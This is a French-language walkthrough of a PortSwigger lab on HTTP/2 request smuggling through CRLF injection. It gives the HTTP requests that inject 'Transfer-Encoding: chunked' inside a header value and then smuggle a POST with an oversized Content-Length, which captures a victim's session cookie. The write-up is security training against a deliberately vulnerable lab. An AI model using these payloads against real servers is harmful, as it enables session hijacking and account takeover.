---
icon: right-left
---

# Smuggling HTTP/2 par injection CRLF

### HTTP/2 request smuggling via CRLF injection

{% embed url="https://portswigger.net/web-security/request-smuggling/advanced/lab-request-smuggling-h2-request-smuggling-via-crlf-injection" %}

Ce laboratoire est vulnérable au request smuggling parce que le serveur frontal convertit les requêtes HTTP/2 en HTTP/1 et n’assainit pas correctement certains en-têtes entrants.

L’objectif est d’exploiter un vecteur de smuggling spécifique à HTTP/2 afin d’accéder au compte d’un autre utilisateur. La victime consulte la page d’accueil toutes les 15 secondes.

<figure><img src="../../.gitbook/assets/{BC934485-CFD3-41F6-96DE-952340034060}.png" alt=""><figcaption></figcaption></figure>

On observe que l’application conserve un historique des recherches, lequel est lié directement au cookie de session.

<figure><img src="../../.gitbook/assets/{84A82527-6131-472A-B9EE-A6D0C8569625}.png" alt=""><figcaption></figcaption></figure>

On commence par envoyer une requête de test, mais aucun comportement anormal n’apparaît

```http
Host: 0ad200fd030e8566803cd541002300e6.web-security-academy.net
Transfer-Encoding: chunked

0

GET /error HTTP/1.1
Host: 0ad200fd030e8566803cd541002300e6.web-security-academy.net
Content-Length: 18

test=testing
```

L’inspection montre que la validation des en-têtes liés à **Transfer-Encoding** est insuffisante.\
Nous tentons donc de contourner le filtrage : suppression du `chunked` original et ajout d’un nouvel en-tête arbitraire dans HTTP/2.

```http
Transfer-Encoding: chunked
```

Dans Burp, on ajoute :

```http
Name: 
test
Value:
test
Transfer-Encoding: chunked
```

<figure><img src="../../.gitbook/assets/{21907EDE-8063-484A-8F15-A2E56DBAA61A}.png" alt="" width="358"><figcaption></figcaption></figure>

Le serveur accepte la modification, confirmant une mauvaise sanitisation des en-têtes.

<figure><img src="../../.gitbook/assets/{59533219-2480-4BCD-9018-F4D7B976B2A5}.png" alt=""><figcaption></figcaption></figure>

L’idée est de pousser la victime à **faire une requête de recherche contenant notre propre cookie de session**, tout en injectant un **Content-Length excessif** afin que sa requête suivante soit concaténée avec la nôtre.

Payload smuggled :

```http
0

POST / HTTP/1.1
Host: 0ad200fd030e8566803cd541002300e6.web-security-academy.net
Cookie: session=Vfo5XHvHSzPQIuPLitJnpePRWRlNbkaW;
Content-Length: 850

search=x
```

Lorsque le serveur traite la requête suivante — celle de la victime — son contenu apparaît dans notre réponse, intégrant **ses en-têtes et notamment son cookie de session**.

<figure><img src="../../.gitbook/assets/{68CD39C5-D8A4-44FC-A3EA-8F2E488E5266}.png" alt=""><figcaption></figcaption></figure>

Ainsi, nous pouvons **voler la session de l’utilisateur** et accéder à son compte.

<figure><img src="../../.gitbook/assets/{E13AF31E-EC5C-4851-B4B7-DB86EAD6CFED}.png" alt=""><figcaption></figcaption></figure>
